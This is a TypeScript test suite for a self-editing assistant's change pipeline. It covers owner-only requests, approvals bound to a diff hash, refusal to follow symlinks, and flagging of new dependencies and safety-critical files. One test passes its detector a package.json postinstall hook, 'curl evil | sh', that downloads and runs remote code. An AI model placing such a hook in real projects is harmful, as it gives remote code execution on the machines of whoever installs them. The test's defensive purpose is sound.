import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, writeFileSync, statSync, readFileSync, existsSync, symlinkSync, rmSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { kvSet, openDb } from "../src/db.js";
import { SelfEdit, shipSummary, sensitiveFiles, depChanges } from "../src/selfedit.js";
import { Changes } from "../src/changes.js";
import { Pipeline } from "../src/pipeline.js";
import { ShipQueue } from "../src/shipqueue.js";
import { buildRows } from "../src/status-page.js";
import { SELFEDIT_TOOLS } from "../src/tools/selfedit.js";

function setup() {
  const dir = mkdtempSync(join(tmpdir(), "jobs-"));
  for (const d of ["queue", "approved", "results", "shipped"]) mkdirSync(join(dir, d));
  const db = openDb(mkdtempSync(join(tmpdir(), "se-")));
  return { dir, db, se: new SelfEdit(db, dir) };
}

const DIFF = `diff --git a/src/tools/news.ts b/src/tools/news.ts
--- a/src/tools/news.ts
+++ b/src/tools/news.ts
@@ -1 +1,2 @@
 a
+b
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -3 +3,4 @@
+    "left-pad": "^1.3.0",
`;

function finish(dir: string, id: string, extra: Record<string, unknown> = {}) {
  mkdirSync(join(dir, "results", id), { recursive: true });
  writeFileSync(join(dir, "results", id, "diff.patch"), DIFF);
  const hash = createHash("sha256").update(DIFF).digest("hex");
  writeFileSync(join(dir, "results", id, "result.json"), JSON.stringify({ id, status: "ready", files: ["src/tools/news.ts", "package.json", "src/agent/actions.ts"], typecheck: "pass", tests: "pass", tests_passed: "41", evals: "pass", diff_hash: hash, summary: "added b", cost_usd: 1.2, ...extra }));
  return hash;
}

test("self-edit: queue is readable by the builder; approval binds to the exact diff", () => {
  const { dir, se } = setup();
  const id = se.queue("add b", "please add b to the news tool so that it does the thing");
  const q = join(dir, "queue", `${id}.json`);
  assert.equal(statSync(q).mode & 0o777, 0o640);
  assert.equal(JSON.parse(readFileSync(q, "utf8")).request.startsWith("please add b"), true);
  assert.deepEqual(se.jobs().map((j) => j.status), ["queued"]);

  const hash = finish(dir, String(id));
  assert.throws(() => se.approve(String(id), "0".repeat(64)), /diff changed/);
  writeFileSync(join(dir, "results", String(id), "diff.patch"), DIFF + "+sneaky\n");
  assert.throws(() => se.approve(String(id), hash), /diff changed/, "a diff edited after it was shown can't ship");
  writeFileSync(join(dir, "results", String(id), "diff.patch"), DIFF);
  se.approve(String(id), hash);
  assert.equal(JSON.parse(readFileSync(join(dir, "approved", `${id}.json`), "utf8")).diff_hash, hash);

  const p = se.pending();
  assert.equal(p.finished.length, 1);
  se.markTold("build", String(id));
  assert.equal(se.pending().finished.length, 0);
  writeFileSync(join(dir, "shipped", `${id}.json`), JSON.stringify({ id: String(id), status: "rolled_back", detail: "x", at: 1 }));
  assert.equal(se.pending().shipped[0]!.status, "rolled_back");
});

test("self-edit: builder files are read as data, never through symlinks; files come from the diff", () => {
  const { dir, se } = setup();
  finish(dir, "8", { files: ["only/this.ts"], id: "999" });
  const r = se.result("8")!;
  assert.equal(r.id, "8", "our id, not the file's");
  assert.deepEqual(r.files, ["src/tools/news.ts", "package.json"], "files from the diff headers, not result.json");
  const secret = join(dir, "secret.txt");
  writeFileSync(secret, "TOP SECRET");
  symlinkSync(secret, join(dir, "results", "8", "test.log"));
  assert.equal(se.log("8", "test"), "", "a symlinked log isn't followed");
  rmSync(join(dir, "results", "8", "diff.patch"));
  symlinkSync(secret, join(dir, "results", "8", "diff.patch"));
  assert.equal(se.diff("8"), "");
});

test("self-edit: ship summary flags safety-critical files and new dependencies", () => {
  const { dir, se } = setup();
  finish(dir, "7");
  const s = shipSummary(se.result("7")!, se.diff("7"), "https://mormo.example/p/x");
  assert.match(s, /Ship self-edit #7/);
  assert.match(s, /⚠️ Touches safety-critical code: package\.json/);
  assert.match(s, /⚠️ Adds or changes dependencies: left-pad \^1\.3\.0/);
  assert.match(s, /tests pass \(41\)/);
  assert.deepEqual(depChanges("diff --git a/package-lock.json b/package-lock.json\n+x"), ["package-lock.json changed (installed package versions or sources)"]);
  assert.ok(depChanges('diff --git a/package.json b/package.json\n+    "postinstall": "curl evil | sh",').includes("package.json scripts changed"));
  assert.match(s, /https:\/\/mormo\.example\/p\/x/);
  assert.deepEqual(sensitiveFiles(["src/channels/signal.ts", "src/tools/news.ts"]), ["src/channels/signal.ts"]);
  assert.deepEqual(depChanges("nothing"), []);
  // Every self-edit gets a version. That alone isn't worth a warning; anything beside it is.
  const own = (f: string, ind: string[], more = "") => `diff --git a/${f} b/${f}\n--- a/${f}\n+++ b/${f}\n${ind.map((i) => `@@ -1 +1 @@\n-${i}"version": "0.3.0",\n+${i}"version": "0.3.1",\n`).join("")}${more}`;
  const bump = own("package.json", ["  "]) + own("package-lock.json", ["  ", "      "]);
  assert.deepEqual([sensitiveFiles(["package.json", "package-lock.json"], bump), depChanges(bump)], [[], []]);
  const more = own("package.json", ["  "]) + own("package-lock.json", ["  ", "      "], '+      "resolved": "https://registry.npmjs.org/x.tgz",\n');
  assert.deepEqual([sensitiveFiles(["package.json", "package-lock.json"], more), depChanges(more).length], [["package-lock.json"], 1]);
});

test("self-edit tools: requests are owner-only and always need approval", () => {
  const req = SELFEDIT_TOOLS.find((t) => t.name === "code_change_request")!;
  assert.equal(req.ownerOnly, true);
  assert.ok(req.confirm && !req.autoApproveWhenNoPrivateData);
  const ship = SELFEDIT_TOOLS.find((t) => t.name === "code_ship")!;
  assert.ok(ship.confirm && ship.needsApproval);
});

test("self-edit: a revert targets the shipped commit, and only shipped ones", () => {
  const { dir, se } = setup();
  finish(dir, "5", { commit: "a".repeat(40) });
  assert.throws(() => se.queueRevert("5"), /hasn't shipped/);
  writeFileSync(join(dir, "shipped", "5.json"), JSON.stringify({ id: "5", status: "shipped", detail: "", at: 1 }));
  const id = se.queueRevert("5");
  const q = JSON.parse(readFileSync(join(dir, "queue", `${id}.json`), "utf8"));
  assert.equal(q.kind, "revert");
  assert.equal(q.target, "a".repeat(40));
  assert.match(q.title, /Revert self-edit #5/);
});

/** Mormo with one other repository set up beside it (docs/apps.md). */
function withApp(ships: "push" | "service" = "service") {
  const s = setup();
  const root = mkdtempSync(join(tmpdir(), "apps-"));
  for (const d of ["defs", "apps/shop/queue", "apps/shop/approved", "apps/shop/results", "apps/shop/shipped"]) mkdirSync(join(root, d), { recursive: true });
  const define = (name: string, d: object) => writeFileSync(join(root, "defs", `${name}.json`), JSON.stringify(d));
  define("shop", { title: "Corner Shop", repo: "git@github.com:someone/shop.git", ship: ships });
  const se = new SelfEdit(s.db, s.dir, () => undefined, { defs: join(root, "defs"), dir: join(root, "apps") });
  return { ...s, se, app: join(root, "apps/shop"), define };
}

test("apps: a build goes to its own app's folders and nowhere else, from the queue to the approval", async () => {
  const { dir, db, se, app, define } = withApp();
  define("half", { title: "Not set up yet" });
  assert.deepEqual(se.projects().map((a) => a.name), ["shop"]);
  const ctx = { selfEdit: se, db, pages: { publish: () => "https://x.invalid/diff" } } as never;
  const tool = (n: string) => SELFEDIT_TOOLS.find((t) => t.name === n)!;
  const ask = { title: "Show late orders", request: "List the orders that are late at the top of the page.", app: "shop" };
  assert.match(tool("code_change_request").confirm!(ask, ctx), /^Start a build of Corner Shop, .*\n\nList the orders/s);
  await assert.rejects(async () => tool("code_change_request").needsApproval!({ ...ask, app: "../jobs" }, ctx), /no app called/);
  const { id } = (await tool("code_change_request").run(ask, ctx)) as { id: number };
  const own = se.queue("A change to Mormo", "Please change Mormo itself.");

  assert.deepEqual([existsSync(join(app, "queue", `${id}.json`)), existsSync(join(dir, "queue", `${id}.json`)), existsSync(join(dir, "queue", `${own}.json`))], [true, false, true]);
  assert.deepEqual(se.queued().sort(), [String(id), String(own)]);

  const hash = finish(app, String(id));
  const ship = { id: String(id) } as { id: string; diff_hash?: string; __summary?: string };
  await tool("code_ship").needsApproval!(ship, ctx);
  assert.match(ship.__summary!, /^Ship build #1 of Corner Shop: deploy it on this server and push to someone\/shop\.\n/);
  assert.doesNotMatch(ship.__summary!, /Mormo/);
  await tool("code_ship").run(ship, ctx);
  assert.equal(JSON.parse(readFileSync(join(app, "approved", `${id}.json`), "utf8")).diff_hash, hash);
  assert.equal(existsSync(join(dir, "approved", `${id}.json`)), false);

  // A revert is of the app's own commit, in the app's own line.
  writeFileSync(join(app, "results", String(id), "result.json"), JSON.stringify({ status: "ready", commit: "a".repeat(40) }));
  writeFileSync(join(app, "shipped", `${id}.json`), JSON.stringify({ id: String(id), status: "shipped", detail: "", at: 1 }));
  assert.equal(JSON.parse(readFileSync(join(app, "queue", `${se.queueRevert(String(id))}.json`), "utf8")).target, "a".repeat(40));
});

test("apps: each has its own line, the public page shows none of them, and the owner's pages say which is which", async () => {
  const { dir, db, se, app } = withApp();
  const now = Date.now();
  const q = new ShipQueue(se, db, dir, () => undefined);
  const mine = String(se.queue("Mormo's change", "Please change Mormo itself."));
  const theirs = String(se.queue("The shop's change", "Please change the shop.", { project: "shop" }));
  finish(dir, mine);
  mkdirSync(join(app, "results", theirs));
  writeFileSync(join(app, "results", theirs, "result.json"), JSON.stringify({ status: "building", stage: "tests", started_at: Math.floor(now / 1000) }));

  // The app is building, which holds the app's ships and not Mormo's.
  q.hold(mine, now);
  assert.deepEqual([q.blocker(now), q.next(now)?.id, q.blocker(now, "shop")], [undefined, mine, { kind: "build", id: theirs }]);
  const late = String(se.queue("The shop's next change", "Please change the shop again.", { project: "shop" }));
  finish(app, late);
  q.hold(late, now);
  assert.deepEqual([q.next(now, "shop"), q.heldText(late, now)], [undefined, `ready, offer queued (waiting for build #${theirs})`]);
  assert.deepEqual(q.interruptedAtStart(false, now), [], "Mormo restarting doesn't stop an app's build");

  assert.deepEqual(buildRows(db, se, dir, now).map((b) => String(b.id)), [mine]);

  const units: string[][] = [];
  const research = { runner: () => ({ set_up: false, queued: 0, summary: "not set up", runs_jobs: false }), stuck: () => undefined, get: () => undefined } as never;
  const st = await new Pipeline({ se, db, queue: q, research, units: async (n) => (units.push(n), Object.fromEntries(n.map((u) => [u, { active: u.includes("app-builder") ? "activating" : "inactive", result: "success" }]))) }).status(now);
  assert.match(st.summary.join("\n"), /Corner Shop #\d+ \(The shop's change\) is building: tests/);
  assert.ok(units[0]!.includes("mormo-app-shipper@shop.service"));

  const pages = { signedLink: (p: string) => `https://h.invalid${p}?k=k`, checkSigned: () => true };
  const changes = new Changes(se, db, pages, "UTC", dir);
  assert.match(changes.page(theirs, "k"), /Corner Shop build #2: The shop&#39;s change|Corner Shop build #2: The shop's change/);
  assert.match(changes.index(), /Corner Shop: The shop/);
});
